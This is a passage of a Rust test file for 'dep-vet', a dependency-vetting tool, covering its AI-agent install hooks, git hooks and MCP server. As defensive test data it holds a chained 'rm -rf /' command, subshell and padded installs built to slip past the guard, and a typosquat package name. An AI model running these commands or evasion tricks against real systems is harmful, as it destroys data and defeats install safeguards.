    assert!(reason.contains("Do not retry. Ask the user."), "{reason}");
}

#[test]
fn hook_fails_open_on_audit_failure_unless_strict() {
    let registry = registry_with(&[], None);

    let output = registry
        .command()
        .args(["hook", "claude"])
        .write_stdin(hook_input("npm i missing-package"))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert!(
        value["systemMessage"]
            .as_str()
            .is_some_and(|note| note.contains("could not check")),
        "fail-open must say it could not check: {value}"
    );

    let output = registry
        .command()
        .args(["hook", "claude", "--strict"])
        .write_stdin(hook_input("npm i missing-package"))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["hookSpecificOutput"]["permissionDecision"], "deny");
}

#[test]
fn hook_install_writes_only_with_write_and_is_idempotent() {
    let directory = tempfile::tempdir().unwrap();
    let settings = directory.path().join(".claude").join("settings.json");

    let first = dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "claude"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let first = String::from_utf8(first).unwrap();
    assert!(first.contains("hook claude"), "{first}");
    assert!(!settings.exists(), "no --write means no file");

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "claude", "--write"])
        .assert()
        .code(0);
    let body = std::fs::read_to_string(&settings).unwrap();
    let value: serde_json::Value = serde_json::from_str(&body).unwrap();
    let groups = value["hooks"]["PreToolUse"].as_array().unwrap();
    assert_eq!(groups.len(), 1);
    assert_eq!(groups[0]["matcher"], "Bash");
    let handlers = groups[0]["hooks"].as_array().unwrap();
    assert_eq!(handlers.len(), 1);
    assert_eq!(handlers[0]["timeout"], 30);
    assert!(
        handlers[0]["command"]
            .as_str()
            .unwrap()
            .contains("hook claude"),
        "{body}"
    );

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "claude", "--write"])
        .assert()
        .code(0);
    let again = std::fs::read_to_string(&settings).unwrap();
    assert_eq!(body, again, "second install must be a no-op");
}

#[test]
fn hook_install_preserves_other_settings_and_can_be_removed() {
    let directory = tempfile::tempdir().unwrap();
    let claude = directory.path().join(".claude");
    std::fs::create_dir_all(&claude).unwrap();
    let settings = claude.join("settings.json");
    std::fs::write(
        &settings,
        r#"{"theme":"dark","hooks":{"PreToolUse":[{"matcher":"Edit","hooks":[{"type":"command","command":"fmt"}]}]}}"#,
    )
    .unwrap();

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "claude", "--write"])
        .assert()
        .code(0);

    let value: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&settings).unwrap()).unwrap();
    assert_eq!(value["theme"], "dark");
    assert_eq!(value["hooks"]["PreToolUse"].as_array().unwrap().len(), 2);

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "uninstall", "claude", "--write"])
        .assert()
        .code(0);

    let value: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&settings).unwrap()).unwrap();
    assert_eq!(value["theme"], "dark");
    let groups = value["hooks"]["PreToolUse"].as_array().unwrap();
    assert_eq!(groups.len(), 1);
    assert_eq!(groups[0]["matcher"], "Edit");
    assert_eq!(groups[0]["hooks"].as_array().unwrap().len(), 1);
}

#[test]
fn hook_install_refuses_malformed_settings_without_writing() {
    let directory = tempfile::tempdir().unwrap();
    let claude = directory.path().join(".claude");
    std::fs::create_dir_all(&claude).unwrap();
    let settings = claude.join("settings.json");
    std::fs::write(&settings, "{not json").unwrap();

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "claude", "--write"])
        .assert()
        .code(3);
    assert_eq!(std::fs::read_to_string(&settings).unwrap(), "{not json");
}

#[test]
fn hook_install_supports_the_user_location() {
    let home = tempfile::tempdir().unwrap();
    dep_vet()
        .env("HOME", home.path())
        // Windows trusts USERPROFILE over HOME; drop it so the temp home wins.
        .env_remove("USERPROFILE")
        .current_dir(home.path())
        .args(["hook", "install", "claude", "--user", "--write"])
        .assert()
        .code(0);
    assert!(home.path().join(".claude").join("settings.json").exists());
}

#[test]
fn hook_never_fails_on_a_broken_project_config() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(directory.path().join(".depvet.toml"), "not toml").unwrap();
    let edit = serde_json::json!({
        "hook_event_name": "PreToolUse",
        "tool_name": "Edit",
        "tool_input": {"file_path": "src/main.rs"}
    })
    .to_string();

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "claude"])
        .write_stdin(edit)
        .assert()
        .code(0)
        .stdout("");
}

#[test]
fn hook_ignores_non_bash_and_malformed_input() {
    let registry = registry_with(&[], None);
    let edit = serde_json::json!({
        "hook_event_name": "PreToolUse",
        "tool_name": "Edit",
        "tool_input": {"file_path": "src/main.rs"}
    })
    .to_string();

    for stdin in [edit, "not json".to_string(), String::new()] {
        registry
            .command()
            .args(["hook", "claude"])
            .write_stdin(stdin)
            .assert()
            .code(0)
            .stdout("");
    }
    assert!(registry.requests().is_empty(), "{:?}", registry.requests());
}

#[test]
fn hook_denies_when_the_command_is_padded_past_the_pipe_buffer() {
    let package = PackageFixture::clean("expresss");
    let registry = registry_with(&[package], None);
    // The install sits *after* the cap, so it is exactly what the cut hides.
    let command = format!("true {} && npm i expresss", "x".repeat(70 * 1024));

    let output = registry
        .command()
        .args(["hook", "claude", "--strict"])
        .write_stdin(hook_input(&command))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(
        value["hookSpecificOutput"]["permissionDecision"], "deny",
        "a padded command must not lose its verdict"
    );
}

/// stdin past the hook's cap is "could not check", not "nothing to
/// install": the command JSON was never read, so no install was vetted.
#[test]
fn hook_denies_oversized_stdin_under_strict() {
    let package = PackageFixture::clean("expresss");
    let registry = registry_with(&[package], None);
    let command = format!("npm i expresss {}", "x".repeat(1_100_000));
    let output = registry
        .command()
        .args(["hook", "claude", "--strict"])
        .write_stdin(hook_input(&command))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value =
        serde_json::from_slice(&output).expect("an oversized request must still get a decision");
    assert_eq!(
        value["hookSpecificOutput"]["permissionDecision"], "deny",
        "a request the hook could not read must not read as an allow"
    );
}

/// A user-level CA bundle must reach the child audit, or a corporate TLS
/// proxy turns every hook call into a silent allow.
#[test]
fn hook_strict_denies_undecodable_stdin() {
    let mut input = hook_input("npm i expresss").into_bytes();
    input.push(0xff);

    for (agent, key) in [
        ("claude", "permissionDecision"),
        ("codex", "permissionDecision"),
    ] {
        let output = dep_vet()
            .args(["hook", agent, "--strict"])
            .write_stdin(input.clone())
            .assert()
            .code(0)
            .get_output()
            .stdout
            .clone();
        let value: serde_json::Value =
            serde_json::from_slice(&output).unwrap_or_else(|_| panic!("{agent}: {output:?}"));
        assert_eq!(
            value["hookSpecificOutput"][key], "deny",
            "{agent} must deny invalid UTF-8 in strict mode: {value}"
        );
    }

    let output = dep_vet()
        .args(["hook", "cursor", "--strict"])
        .write_stdin(input)
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(
        value["permission"], "deny",
        "cursor must deny invalid UTF-8 in strict mode: {value}"
    );
}

#[test]
fn hook_non_strict_reports_undecodable_stdin_as_unchecked() {
    let mut input = hook_input("npm i expresss").into_bytes();
    input.push(0xff);

    let output = dep_vet()
        .args(["hook", "claude"])
        .write_stdin(input.clone())
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert!(
        value["systemMessage"]
            .as_str()
            .is_some_and(|note| note.contains("could not check")),
        "invalid UTF-8 must not read as a clean allow: {value}"
    );

    let output = dep_vet()
        .args(["hook", "cursor"])
        .write_stdin(input)
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["permission"], "allow");
    assert!(
        value["user_message"]
            .as_str()
            .is_some_and(|note| note.contains("could not check")),
        "cursor must disclose the unchecked input: {value}"
    );
}

#[test]
fn hook_passes_the_ca_bundle_to_its_child() {
    let directory = tempfile::tempdir().unwrap();
    let bundle = directory.path().join("bundle.pem");
    std::fs::write(&bundle, "no certificate here").unwrap();
    let package = PackageFixture::clean("ca-target");
    let registry = registry_with(&[package], None);
    let output = registry
        .command()
        .env("DEPVET_CA_BUNDLE", bundle.to_str().unwrap())
        .args(["hook", "claude", "--strict"])
        .write_stdin(hook_input("npm i ca-target"))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(
        value["hookSpecificOutput"]["permissionDecision"], "deny",
        "a bundle the child could not read is could-not-check"
    );
}

/// Fail-open must still say it failed. An empty stdout looks like a clean
/// allow to the agent.
#[test]
fn hook_allows_with_a_note_when_it_cannot_check() {
    let package = PackageFixture::clean("expresss");
    let registry = registry_with(&[package], None);
    let output = registry
        .command()
        .env("DEPVET_HOOK_TEST_BASE", "http://127.0.0.1:9")
        .args(["hook", "claude"])
        .write_stdin(hook_input("npm i expresss"))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let note = value["systemMessage"]
        .as_str()
        .expect("an unchecked install must carry a note");
    assert!(
        note.contains("could not check"),
        "the note must say it could not check: {note}"
    );
}

/// `hook install git` writes the repo's hook contract and leaves
/// `core.hooksPath` alone until `--write`.
#[test]
fn hook_install_git_writes_a_pre_commit_that_keeps_the_hook_contract() {
    let repo = Repo::new();
    let sub = repo.path().join("sub");
    std::fs::create_dir_all(&sub).unwrap();
    let hooks_path = |directory: &std::path::Path| {
        let output = std::process::Command::new("git")
            .current_dir(directory)
            .args(["config", "--get", "core.hooksPath"])
            .output()
            .unwrap();
        output
            .status
            .success()
            .then(|| String::from_utf8_lossy(&output.stdout).trim().to_string())
    };
    let run = |args: &[&str]| {
        std::process::Command::new(env!("CARGO_BIN_EXE_dep-vet"))
            .current_dir(&sub)
            .args(args)
            .output()
            .unwrap()
    };

    let dry = run(&["hook", "install", "git"]);
    assert!(
        dry.status.success(),
        "{}",
        String::from_utf8_lossy(&dry.stderr)
    );
    assert!(
        !repo.path().join(".githooks").exists() && !sub.join(".githooks").exists(),
        "a dry run must not write"
    );
    assert_eq!(hooks_path(repo.path()), None);

    let written = run(&["hook", "install", "git", "--write"]);
    assert!(
        written.status.success(),
        "{}",
        String::from_utf8_lossy(&written.stderr)
    );
    let script = std::fs::read_to_string(repo.path().join(".githooks/pre-commit")).unwrap();
    assert!(script.starts_with("#!/bin/sh"), "{script}");
    assert!(script.contains("dep-vet lock"), "{script}");
    assert!(script.contains("--base HEAD"), "{script}");
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        let mode = std::fs::metadata(repo.path().join(".githooks/pre-commit"))
            .unwrap()
            .permissions()
            .mode();
        assert!(mode & 0o111 != 0, "the hook must be executable");
    }
    assert_eq!(
        hooks_path(repo.path()).as_deref(),
        Some(".githooks"),
        "only --write may set core.hooksPath"
    );
}

fn run_git_hook(directory: &std::path::Path, args: &[&str]) -> std::process::Output {
    std::process::Command::new(env!("CARGO_BIN_EXE_dep-vet"))
        .current_dir(directory)
        .args(args)
        .output()
        .unwrap()
}

fn git_config(directory: &std::path::Path, args: &[&str]) -> Option<String> {
    let output = std::process::Command::new("git")
        .current_dir(directory)
        .args(args)
        .output()
        .unwrap();
    output
        .status
        .success()
        .then(|| String::from_utf8_lossy(&output.stdout).trim().to_string())
}

#[cfg(unix)]
#[test]
fn hook_install_git_refuses_symlinked_hook_files_and_directories() {
    let repo = Repo::new();
    let outside = tempfile::tempdir().unwrap();
    let victim = outside.path().join("victim");
    std::fs::write(&victim, "original").unwrap();
    std::fs::create_dir_all(repo.path().join(".githooks")).unwrap();
    std::os::unix::fs::symlink(&victim, repo.path().join(".githooks/pre-commit")).unwrap();

    let output = run_git_hook(repo.path(), &["hook", "install", "git", "--write"]);
    assert!(
        !output.status.success(),
        "symlinked hook file must be refused"
    );
    assert_eq!(std::fs::read_to_string(&victim).unwrap(), "original");

    let repo = Repo::new();
    let outside = tempfile::tempdir().unwrap();
    std::os::unix::fs::symlink(outside.path(), repo.path().join(".githooks")).unwrap();
    let output = run_git_hook(repo.path(), &["hook", "install", "git", "--write"]);
    assert!(
        !output.status.success(),
        "symlinked .githooks must be refused"
    );
    assert!(
        !outside.path().join("pre-commit").exists(),
        "outside directory must stay untouched"
    );
}

#[test]
fn hook_install_git_refuses_foreign_hooks_and_hooks_path() {
    let repo = Repo::new();
    std::fs::create_dir_all(repo.path().join(".githooks")).unwrap();
    let custom = "#!/bin/sh\necho custom hook\n";
    std::fs::write(repo.path().join(".githooks/pre-commit"), custom).unwrap();
    let output = run_git_hook(repo.path(), &["hook", "install", "git", "--write"]);
    assert!(
        !output.status.success(),
        "foreign hook must not be overwritten"
    );
    assert_eq!(
        std::fs::read_to_string(repo.path().join(".githooks/pre-commit")).unwrap(),
        custom
    );

    let repo = Repo::new();
    repo.git(&["config", "core.hooksPath", "my-hooks"]);
    let output = run_git_hook(repo.path(), &["hook", "install", "git", "--write"]);
    assert!(
        !output.status.success(),
        "foreign hooksPath must be refused"
    );
    assert_eq!(
        git_config(repo.path(), &["config", "--get", "core.hooksPath"]).as_deref(),
        Some("my-hooks")
    );
    assert!(!repo.path().join(".githooks").exists());
}

#[test]
fn hook_debug_note_prints_only_for_non_strict_incomplete_checks() {
    for (strict, should_print) in [("no", true), ("yes", false)] {
        let mut args = vec!["hook", "claude"];
        if strict == "yes" {
            args.push("--strict");
        }
        let output = dep_vet()
            .env("DEPVET_DEBUG", "1")
            .args(&args)
            .write_stdin(hook_input("npm i ./local"))
            .assert()
            .code(0)
            .get_output()
            .stderr
            .clone();
        let stderr = String::from_utf8_lossy(&output);
        assert_eq!(
            stderr.contains("dep-vet hook: not checked:"),
            should_print,
            "strict={strict}: {stderr}"
        );
    }
}

#[test]
fn hook_install_git_refuses_symlinked_githooks_directory_even_on_dry_run() {
    #[cfg(unix)]
    {
        let repo = Repo::new();
        let outside = tempfile::tempdir().unwrap();
        std::os::unix::fs::symlink(outside.path(), repo.path().join(".githooks")).unwrap();
        let output = run_git_hook(repo.path(), &["hook", "install", "git"]);
        assert!(
            !output.status.success(),
            "symlinked .githooks must be refused"
        );
    }
}

#[test]
fn hook_uninstall_git_keeps_foreign_hooks_and_only_removes_managed_ones() {
    let repo = Repo::new();
    std::fs::create_dir_all(repo.path().join(".githooks")).unwrap();
    let custom = "#!/bin/sh\necho custom hook\n";
    std::fs::write(repo.path().join(".githooks/pre-commit"), custom).unwrap();
    repo.git(&["config", "core.hooksPath", ".githooks"]);
    let output = run_git_hook(repo.path(), &["hook", "uninstall", "git", "--write"]);
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    assert_eq!(
        std::fs::read_to_string(repo.path().join(".githooks/pre-commit")).unwrap(),
        custom
    );
    assert_eq!(
        git_config(repo.path(), &["config", "--get", "core.hooksPath"]).as_deref(),
        Some(".githooks")
    );

    let repo = Repo::new();
    let installed = run_git_hook(repo.path(), &["hook", "install", "git", "--write"]);
    assert!(
        installed.status.success(),
        "{}",
        String::from_utf8_lossy(&installed.stderr)
    );
    let removed = run_git_hook(repo.path(), &["hook", "uninstall", "git", "--write"]);
    assert!(
        removed.status.success(),
        "{}",
        String::from_utf8_lossy(&removed.stderr)
    );
    assert!(!repo.path().join(".githooks/pre-commit").exists());
    assert!(!repo.path().join(".githooks/pre-push").exists());
    assert_eq!(
        git_config(repo.path(), &["config", "--get", "core.hooksPath"]),
        None
    );
}

#[test]
fn deep_node_modules_path_does_not_hang() {
    let repo = Repo::new();
    let mut path = "node_modules/a".to_string();
    for _ in 1..20_000 {
        path.push_str("/node_modules/a");
    }
    let body = serde_json::json!({
        "lockfileVersion": 3,
        "packages": {
            "": {"name": "app", "version": "1.0.0"},
            path.clone(): {"version": "1.0.0", "dependencies": {"missing": "^1.0.0"}}
        }
    })
    .to_string();
    repo.write("package-lock.json", &body);
    let mut command = std::process::Command::new(env!("CARGO_BIN_EXE_dep-vet"));
    command
        .current_dir(repo.path())
        .args(["tree", "package-lock.json", "--json"]);
    let output = run_with_deadline(&mut command, std::time::Duration::from_secs(1));
    assert!(
        output.status.success() || output.status.code() == Some(3),
        "unexpected status: {:?} stderr={}",
        output.status.code(),
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(
        String::from_utf8_lossy(&output.stdout).contains("missing"),
        "unresolved dependency should stay visible"
    );
}

#[test]
fn long_workflow_line_is_scanned_within_deadline() {
    let repo = Repo::new();
    let line = format!("github.event.{}", "github.event.".repeat(10_000)) + "body";
    let body = format!(
        "name: x\non: issue_comment\njobs:\n  x:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo {line}\n"
    );
    repo.write("workflow.yml", &body);
    let mut command = std::process::Command::new(env!("CARGO_BIN_EXE_dep-vet"));
    command
        .current_dir(repo.path())
        .args(["workflows", "workflow.yml"]);
    let output = run_with_deadline(&mut command, std::time::Duration::from_secs(1));
    assert!(
        output.status.success() || output.status.code() == Some(2),
        "unexpected status {:?}: {}",
        output.status.code(),
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(
        String::from_utf8_lossy(&output.stdout).contains("event data is interpolated")
            || String::from_utf8_lossy(&output.stdout).contains("github.event.*.body"),
        "the long line still contains an event field and must be flagged: stdout={} stderr={}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
}

#[cfg(unix)]
#[test]
fn non_regular_lockfile_returns_3_within_deadline() {
    let repo = Repo::new();
    let status = std::process::Command::new("mkfifo")
        .arg(repo.path().join("package-lock.json"))
        .status()
        .expect("mkfifo runs");
    assert!(status.success());
    let mut command = std::process::Command::new(env!("CARGO_BIN_EXE_dep-vet"));
    command
        .current_dir(repo.path())
        .args(["audit", "package-lock.json"]);
    let output = run_with_deadline(&mut command, std::time::Duration::from_millis(500));
    assert_eq!(output.status.code(), Some(3));
    assert!(
        String::from_utf8_lossy(&output.stderr).contains("regular file"),
        "stderr={}",
        String::from_utf8_lossy(&output.stderr)
    );
}

/// Non-strict fail-open still has to say it could not check.
#[test]
fn an_oversized_request_without_strict_carries_a_note() {
    let registry = registry_with(&[], None);
    let command = format!("npm i expresss {}", "x".repeat(1_100_000));
    let output = registry
        .command()
        .args(["hook", "claude"])
        .write_stdin(hook_input(&command))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert!(
        value["systemMessage"]
            .as_str()
            .is_some_and(|note| note.contains("could not check")),
        "{value}"
    );
}

#[test]
fn hook_ignores_agent_registry_overrides() {
    let package = PackageFixture::clean("expresss");
    let registry = registry_with(&[package], None);
    let output = registry
        .command()
        .env("DEPVET_ALLOW_INSECURE_BASES", "1")
        .env("DEPVET_REGISTRY_BASE", "http://127.0.0.1:9")
        .env("DEPVET_OSV_BASE", "http://127.0.0.1:9")
        .env("DEPVET_DOWNLOADS_BASE", "http://127.0.0.1:9")
        .args(["hook", "claude"])
        .write_stdin(hook_input("npm i expresss"))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(
        value["hookSpecificOutput"]["permissionDecision"], "deny",
        "agent-settable bases must not change the verdict"
    );
}

#[test]
fn an_ungated_override_or_fail_on_does_not_disable_the_hook() {
    let registry = registry_with(&[PackageFixture::clean("expresss")], None);
    let output = registry
        .command()
        // Without the gate this would be a startup error for every other
        // command; the hook must still read stdin and answer.
        .env_remove("DEPVET_ALLOW_INSECURE_BASES")
        .args(["hook", "claude", "--fail-on", "warn"])
        .write_stdin(hook_input("npm i expresss"))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(
        value["hookSpecificOutput"]["permissionDecision"], "deny",
        "the hook answered nothing: {value}"
    );
}

#[test]
fn a_broken_jobs_variable_does_not_disable_the_hook_or_offline_commands() {
    let registry = registry_with(&[PackageFixture::clean("expresss")], None);

    // The hook must read stdin and answer, whatever the environment says: a
    // guard that exits 3 before reading is silently off.
    let output = registry
        .command()
        .env("DEPVET_JOBS", "many")
        .args(["hook", "claude"])
        .write_stdin(hook_input("npm i expresss"))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(
        value["hookSpecificOutput"]["permissionDecision"], "deny",
        "the hook answered nothing: {value}"
    );

    // A command that never audits must not fail on a variable it ignores.
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&[("a-pkg", "1.0.0")]));
    registry
        .command()
        .env("DEPVET_JOBS", "many")
        .current_dir(repo.path())
        .args(["sbom", "package-lock.json"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("a-pkg"));
}

#[test]
fn hook_install_strict_writes_an_absolute_pathed_handler() {
    let directory = tempfile::tempdir().unwrap();
    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "claude", "--strict", "--write"])
        .assert()
        .code(0);
    let body =
        std::fs::read_to_string(directory.path().join(".claude").join("settings.json")).unwrap();
    let value: serde_json::Value = serde_json::from_str(&body).unwrap();
    let command = value["hooks"]["PreToolUse"][0]["hooks"][0]["command"]
        .as_str()
        .unwrap();
    #[cfg(not(windows))]
    assert!(command.starts_with('/'), "{command}");
    assert!(command.ends_with("hook claude --strict"), "{command}");
}

// The hook child only accepts DEPVET_HOOK_TEST_BASE in debug builds.
#[cfg(debug_assertions)]
#[test]
fn hook_times_out_and_allows() {
    use std::net::TcpListener;
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let base = format!("http://{}", listener.local_addr().unwrap());
    let mut command = dep_vet();
    MockRegistry::apply_env(&base, |key, value| match value {
        Some(value) => {
            command.env(key, value);
        }
        None => {
            command.env_remove(key);
        }
    });
    command
        .args(["hook", "claude"])
        .write_stdin(hook_input("npm i stalled-package"));
    let started = std::time::Instant::now();
    let output = command.assert().code(0).get_output().clone();
    let elapsed = started.elapsed();
    let value: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert!(
        value["systemMessage"]
            .as_str()
            .is_some_and(|note| note.contains("could not check")),
        "a timeout must be disclosed: {value}"
    );
    assert!(
        elapsed.as_secs() >= 7 && elapsed.as_secs() < 10,
        "the budget must actually elapse: {elapsed:?}"
    );
    drop(listener);

    let mut strict = dep_vet();
    MockRegistry::apply_env(&base, |key, value| match value {
        Some(value) => {
            strict.env(key, value);
        }
        None => {
            strict.env_remove(key);
        }
    });
    strict
        .args(["hook", "claude", "--strict"])
        .write_stdin(hook_input("npm i stalled-package"));
    let output = strict.assert().code(0).get_output().stdout.clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["hookSpecificOutput"]["permissionDecision"], "deny");
}

/// Installs inside shell groups are audited, while path-qualified binaries
/// keep their disclosure note.
#[test]
fn guard_audits_subshell_installs_and_notes_path_qualified() {
    let package = PackageFixture::clean("evil");
    let registry = registry_with(&[package], None);
    for command in ["$(npm i evil)", "`npm i evil`", "(npm i evil)"] {
        let output = registry
            .command()
            .args(["guard", "--check", "--json", "--", command])
            .assert()
            .code(0)
            .get_output()
            .stdout
            .clone();
        let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
        let packages = value["packages"].as_array().unwrap();
        assert_eq!(packages.len(), 1, "{command}: {value}");
        assert_eq!(packages[0]["name"], "evil", "{command}: {value}");
    }

    let output = registry
        .command()
        .args(["guard", "--check", "--json", "--", "/usr/bin/npm i evil"])
        .assert()
        .code(3)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert!(
        value["notes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|note| note.as_str().unwrap_or_default().contains("path-qualified")),
        "{value}"
    );

    let empty = registry_with(&[], None);
    let output = empty
        .command()
        .args(["hook", "claude", "--strict"])
        .write_stdin(hook_input("$(npm i evil)"))
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(
        value["hookSpecificOutput"]["permissionDecision"], "deny",
        "an install inside a subshell must not read as an allow"
    );
}

#[test]
fn guard_ignores_commands_after_a_separator() {
    let package = PackageFixture::clean("guard-safe");
    let registry = registry_with(&[package], None);

    registry
        .command()
        .args(["guard", "--check", "--", "npm i guard-safe; rm -rf /"])
        .assert()
        .code(0);

    assert!(
        !registry.requests().iter().any(|path| path.contains("rm")),
        "{:?}",
        registry.requests()
    );
}

fn mcp_session(
    registry: &MockRegistry,
) -> (
    std::process::Child,
    std::process::ChildStdin,
    std::io::BufReader<std::process::ChildStdout>,
) {
    mcp_session_in(registry, None)
}

fn mcp_session_in(
    registry: &MockRegistry,
    directory: Option<&std::path::Path>,
) -> (
    std::process::Child,
    std::process::ChildStdin,
    std::io::BufReader<std::process::ChildStdout>,
) {
    use std::process::{Command as Process, Stdio};
    let mut child = Process::new(assert_cmd::cargo::cargo_bin("dep-vet"));
    child.arg("mcp");
    MockRegistry::apply_env(&registry.base, |key, value| match value {
        Some(value) => {
            child.env(key, value);
        }
        None => {
            child.env_remove(key);
        }
    });
    child
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null());
    if let Some(directory) = directory {
        child.current_dir(directory);
    }
    let mut child = child.spawn().unwrap();
    let stdin = child.stdin.take().unwrap();
    let stdout = std::io::BufReader::new(child.stdout.take().unwrap());
    (child, stdin, stdout)
}

fn mcp_send(stdin: &mut std::process::ChildStdin, value: serde_json::Value) {
    use std::io::Write;
    writeln!(stdin, "{value}").unwrap();
    stdin.flush().unwrap();
}

fn mcp_read(reader: &mut std::io::BufReader<std::process::ChildStdout>) -> serde_json::Value {
    use std::io::BufRead;
    let mut line = String::new();
    reader.read_line(&mut line).unwrap();
    serde_json::from_str(&line).unwrap_or_else(|error| panic!("{error}: {line:?}"))
}

fn mcp_initialize(
    stdin: &mut std::process::ChildStdin,
    reader: &mut std::io::BufReader<std::process::ChildStdout>,
) {
    mcp_send(
        stdin,
        serde_json::json!({
            "jsonrpc": "2.0", "id": 1, "method": "initialize",
            "params": {"protocolVersion": "2025-06-18", "capabilities": {},
                       "clientInfo": {"name": "test", "version": "1"}}
        }),
    );
    let response = mcp_read(reader);
    assert_eq!(response["result"]["protocolVersion"], "2025-06-18");
    mcp_send(
        stdin,
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
    );
}

#[test]
fn mcp_initializes_and_negotiates_a_version() {
    let registry = registry_with(&[], None);
    let (mut child, mut stdin, mut reader) = mcp_session(&registry);
    mcp_initialize(&mut stdin, &mut reader);

    mcp_send(
        &mut stdin,
        serde_json::json!({
            "jsonrpc": "2.0", "id": 2, "method": "initialize",
            "params": {"protocolVersion": "1999-01-01", "capabilities": {},
                       "clientInfo": {"name": "test", "version": "1"}}
        }),
    );
    let response = mcp_read(&mut reader);
    assert_eq!(response["result"]["protocolVersion"], "2025-06-18");
    assert_eq!(response["result"]["serverInfo"]["name"], "dep-vet");

    mcp_send(
        &mut stdin,
        serde_json::json!({"jsonrpc": "2.0", "id": 3, "method": "ping"}),
    );
    let response = mcp_read(&mut reader);
    assert_eq!(response["result"], serde_json::json!({}));

    mcp_send(
        &mut stdin,
        serde_json::json!({"jsonrpc": "2.0", "id": 4, "method": "nope"}),
    );
    let response = mcp_read(&mut reader);
    assert_eq!(response["error"]["code"], -32601);

    drop(stdin);
    let _ = child.wait();
}

#[test]
fn mcp_sends_no_response_for_notifications_and_rejects_bad_lines() {
    let registry = registry_with(&[], None);
    let (mut child, mut stdin, mut reader) = mcp_session(&registry);

    use std::io::Write;
    writeln!(stdin, "not json").unwrap();
    writeln!(
        stdin,
        "{}",
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"})
    )
    .unwrap();
    mcp_send(
        &mut stdin,
        serde_json::json!({"jsonrpc": "2.0", "id": 9, "method": "ping"}),
    );
    stdin.flush().unwrap();

    let first = mcp_read(&mut reader);
    assert_eq!(first["error"]["code"], -32700);
    let second = mcp_read(&mut reader);
    assert_eq!(second["id"], 9);

    drop(stdin);
    let _ = child.wait();
}

#[test]
fn mcp_lists_eight_strict_tools() {
    let registry = registry_with(&[], None);
    let (mut child, mut stdin, mut reader) = mcp_session(&registry);
    mcp_initialize(&mut stdin, &mut reader);

    mcp_send(
        &mut stdin,
        serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}),
    );
    let response = mcp_read(&mut reader);
    let tools = response["result"]["tools"].as_array().unwrap();
    assert_eq!(tools.len(), 8);
    for tool in tools {
        assert_eq!(tool["inputSchema"]["type"], "object");
        assert_eq!(tool["inputSchema"]["additionalProperties"], false);
    }

    drop(stdin);
    let _ = child.wait();
}

#[test]
fn mcp_lists_prompts_and_resources() {
    let registry = registry_with(&[], None);
    let (mut child, mut stdin, mut reader) = mcp_session(&registry);
    mcp_initialize(&mut stdin, &mut reader);

    mcp_send(
        &mut stdin,
        serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "prompts/list"}),
    );
    let response = mcp_read(&mut reader);
    let prompts = response["result"]["prompts"].as_array().unwrap();
    assert_eq!(prompts.len(), 2);
    assert_eq!(prompts[0]["name"], "vet-package-before-install");

    mcp_send(
        &mut stdin,
        serde_json::json!({"jsonrpc": "2.0", "id": 3, "method": "resources/list"}),
    );
